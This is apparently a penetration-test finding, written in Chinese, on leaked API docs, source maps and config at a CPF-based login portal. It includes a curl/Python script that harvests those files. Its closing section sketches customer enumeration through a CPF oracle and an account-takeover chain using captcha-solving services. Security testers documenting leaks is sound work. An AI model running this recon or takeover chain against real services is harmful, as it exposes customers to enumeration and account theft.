# AuthCorp 客户身份域（注册/改密）三件套匿名泄露：api-docs + source map + environments/default.json

> 形态：SPA 挂在门户子路径（本例 `/autenticacao`），后端是同前缀的 Spring Boot BFF。
> 同一路径下同时能匿名读到「接口文档 / 前端源码 / 环境配置」，三者互相补全，
> 等于把一条 **「按 CPF 建号 / 改密」的 ATO 链** 的完整接口地图交到手上。
> 注意性质：业务端点被服务端 reCAPTCHA Enterprise 校验挡住，这是**信息泄露**，不是接口未授权。

## 一、三个暴露点与各自的价值

| 暴露点 | 内容 | 情报价值 |
|---|---|---|
| `GET /<app>/bff/v3/api-docs` | springdoc OpenAPI 3（本例 13 个 path，11196 B） | 端点地图 + 必填 header + 内部 BFF 主机名 |
| `GET /<app>/static/js/main.<hash>.chunk.js.map` | 生产 source map（本例 162588 B，56 个 React 源文件） | 全流程状态机、表单字段名、前端校验、下游服务名 |
| `GET /<app>/assets/environments/default.json` | 构建期环境配置（本例 681 B） | 后端基址、LGPD 同意服务内部主机、身份域（auth-pbc）、reCAPTCHA site key |

三者缺一，攻击面都不完整：文档给路径，源码给参数与顺序，配置给下游主机。

## 二、实测形态（已脱敏，主机用占位符）

### 1) 接口文档匿名可读
```
GET /<app>/bff/v3/api-docs HTTP/1.1
Host: <portal>.<org-domain>
Accept: application/json
```
```
HTTP/1.1 200 OK
Content-Type: application/json
Content-Length: 11196

{"openapi":"3.0.x",
 "info":{"title":"AuthCorp BFF Documentation"},
 "servers":[{"url":"https://<svc>-bff.prd.<internal-domain>/<app>/bff"}],
 "paths":{ /* 13 项 */ },
 "components":{"schemas":{ /* ... */ }}}
```
解析结果（本例量级）：
```
paths = 13, servers = ["https://<svc>-bff.prd.<internal-domain>/<app>/bff"]
全部 13 个 path 的 parameters 中都含 required header: captchatoken
```
文档里暴露的业务面（脱敏，按功能分类）：
```
POST /<app>/bff/<svc>/auth/cadastro/*           注册（createNotAssociate 等）
POST /<app>/bff/<svc>/auth/senha/*              改密 / 重置
POST /<app>/bff/<svc>/auth/mfa/codigo           发送验证码（SMS/邮箱）
POST /<app>/bff/<svc>/auth/mfa/validar          OTP 校验
GET  /<app>/bff/<svc>/auth/person/status        personStatus oracle（按 CPF 判存在/状态）
POST /<app>/bff/<svc>/auth/person/action        直接设置密码（person/action）
POST /<app>/bff/<svc>/config/maildomainignore/action
```
判读：`person/status` 是天然的**账号存在性 oracle**（可批量探测 CPF 是否已注册），
`person/action` 是**直接写密码**面 —— 一旦拿到有效 reCAPTCHA token，链路闭合。

### 2) 生产前端 source map 匿名下发
```
GET /<app>/static/js/main.<hash>.chunk.js.map HTTP/1.1
Host: <portal>.<org-domain>
```
```
HTTP/1.1 200 OK
Content-Length: 162588
（JSON 体，sourcesContent 数组 56 项）
```
从 `sourcesContent` 可直接读到（脱敏）：
```
src/pages/Token.*          MFA 验证码页：提交字段、重发节流、错误码分支
src/pages/Senha.*          改密页：新旧密码字段名、强度规则
src/pages/CadastroUsuario.* 注册页：CPF/邮箱/手机字段与步骤顺序
src/services/authcorpApi.js 所有 API 封装：路径、方法、header、超时
```
源码价值 > 文档：能还原「先 personStatus 探测 → 发 MFA → 校验 OTP → person/action 设密码」的
完整状态机，以及前端如何注入 `captchatoken`（从而确定 token 的取得与复用口径）。

### 3) 环境配置泄露
```
GET /<app>/assets/environments/default.json HTTP/1.1
```
```
HTTP/1.1 200 OK
Content-Length: 681

{"apis":{
   "autenticacaoApi":"https://<portal>/<app>/bff",
   "consentimentoApi":"https://<lgpd-svc>.prd-<internal-domain>/api/v1"},
 "authorizationEndpoints":{
   "authPbc":"https://api.<internal-domain>/auth-pbc/realms/public/..."},
 "reCaptchaKey":"<RECAPTCHA_SITE_KEY_PUBLIC>"}
```
要点：`consentimentoApi` / `authPbc` 是**另一条业务线的内部主机与身份域**，
通常公网 NXDOMAIN，只作内网阶段的目标命名，不要在上面消耗时间。

### 4) captcha 校验 URL 拼接点：空 header 回显内部路径
```
POST /<app>/bff/<svc>/config/maildomainignore/action HTTP/1.1
Host: <portal>.<org-domain>
Content-Type: application/json
captchatoken;

{"mail":"probe@example.com"}
```
```
HTTP/1.1 404
{"timestamp":"2026-11-14T03:53:xx.xxx+0000","status":404,"error":"Not Found",
 "message":"No message available","path":"/<svc>/captcha/validate/captchatoken/"}
```
这说明服务端把 header 值直接拼进内部校验 URL（空值就露出内部路径骨架）。
**边界**：主机与路径前缀是固定的，`../` 遍历未成功，不能升级为 SSRF；
只作指纹与「校验实现粗糙」的证据。

### 5) 阴性/对照
```
所有 13 个业务端点，不带 / 带空 captchatoken  → 全部被服务端 reCAPTCHA 校验拒绝
非 /autenticacao 前缀的 api-docs 变体          → 依站点而定，需逐个前缀试
```
⇒ 严重度按 **low（信息泄露）** 记；不得写成「注册/改密接口未授权可写」。

## 三、判定清单
| 观察 | 结论 |
|---|---|
| 200 + application/json + json.load 成功 + 含 openapi/paths | 文档未授权可读，成立 |
| servers[].url 为 `*-bff.prd.<internal>` 且公网 NXDOMAIN | 内部主机名泄露（情报价值） |
| source map 200 且 sourcesContent 非空 | 生产源码泄露，可还原全流程 |
| default.json 200 且解析出 apis / authorizationEndpoints | 配置面泄露（下游主机+身份域+site key） |
| 200 但 text/html | SPA 回落 / 代理页，假阳性 |
| 403 固定长度 HTML | CDN/WAF 拦截页，换 UA / 换出口 |
| 业务端点无 captchatoken 即被拒 | 说明有服务端校验，**别升级定性** |

## 四、复现脚本
```bash
HOST='<portal>.<org-domain>'
APP='/autenticacao'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0 Safari/537.36'
OUT=./authcorp-leak; mkdir -p "$OUT"

curl -sk --noproxy '*' -A "$UA" -o "$OUT/docs.json" -w "docs %{http_code} %{size_download}\n" \
     "https://$HOST$APP/bff/v3/api-docs"
curl -sk --noproxy '*' -A "$UA" -o "$OUT/env.json"  -w "env  %{http_code} %{size_download}\n" \
     "https://$HOST$APP/assets/environments/default.json"
curl -sk --noproxy '*' -A "$UA" "https://$HOST$APP/" \
     | grep -oE '/?static/js/[A-Za-z0-9._-]+\.js' | sort -u | tee "$OUT/js.txt"
while read -r J; do
  curl -sk --noproxy '*' -A "$UA" -o "$OUT/$(basename "$J").map" \
       -w "map $J %{http_code} %{size_download}\n" "https://$HOST$J.map"
  sleep 3
done < "$OUT/js.txt"

python3 - "$OUT" <<'PY'
import json,sys,glob,os
o=sys.argv[1]
d=json.load(open(os.path.join(o,'docs.json')))
print('title  :', d['info'].get('title'))
print('servers:', [s.get('url') for s in d.get('servers',[])])
print('paths  :', len(d.get('paths',{})), 'schemas:', len(d.get('components',{}).get('schemas',{})))
for p,ops in d.get('paths',{}).items():
    for m,op in ops.items():
        if m in ('get','post','put','patch','delete'):
            print(' ', m.upper(), p)
e=json.load(open(os.path.join(o,'env.json')))
print('apis   :', json.dumps(e.get('apis',{}), ensure_ascii=False))
print('authz  :', json.dumps(e.get('authorizationEndpoints',{}), ensure_ascii=False))
for f in glob.glob(os.path.join(o,'*.map')):
    try: m=json.load(open(f))
    except Exception: continue
    print('MAP', os.path.basename(f), 'sources:', len(m.get('sourcesContent') or []))
    for s in (m.get('sources') or [])[:10]: print('   ', s)
PY
```

## 五、后续利用方向
1. **先确认鉴权口径**：拿一个不带 captchatoken 的请求打业务端点，若被拒 → 定性锁死在信息泄露；
   若某端点意外 200/回业务数据，则升级为未授权，另立条目。
2. **personStatus oracle**：按 CPF 探测注册状态，是枚举真实客户的低成本手段（注意频率与合规）。
3. **reCAPTCHA token 的取得**：读 `services/authcorpApi.js` 与 Token 页源码，确认 site key 与
   校验路径；若能以自动化/打码方式取得有效 token，则「发 MFA → 校验 OTP → person/action 设密码」
   链路即闭合，但**这属于需要授权的写操作，未授权不要执行**。
4. **横向**：同一门户其它子路径（/<app2>/bff、/services/<svc>）按同样三件套逐个扫，
   这类遗漏通常是构建/部署模版级问题，不会只出现在一处。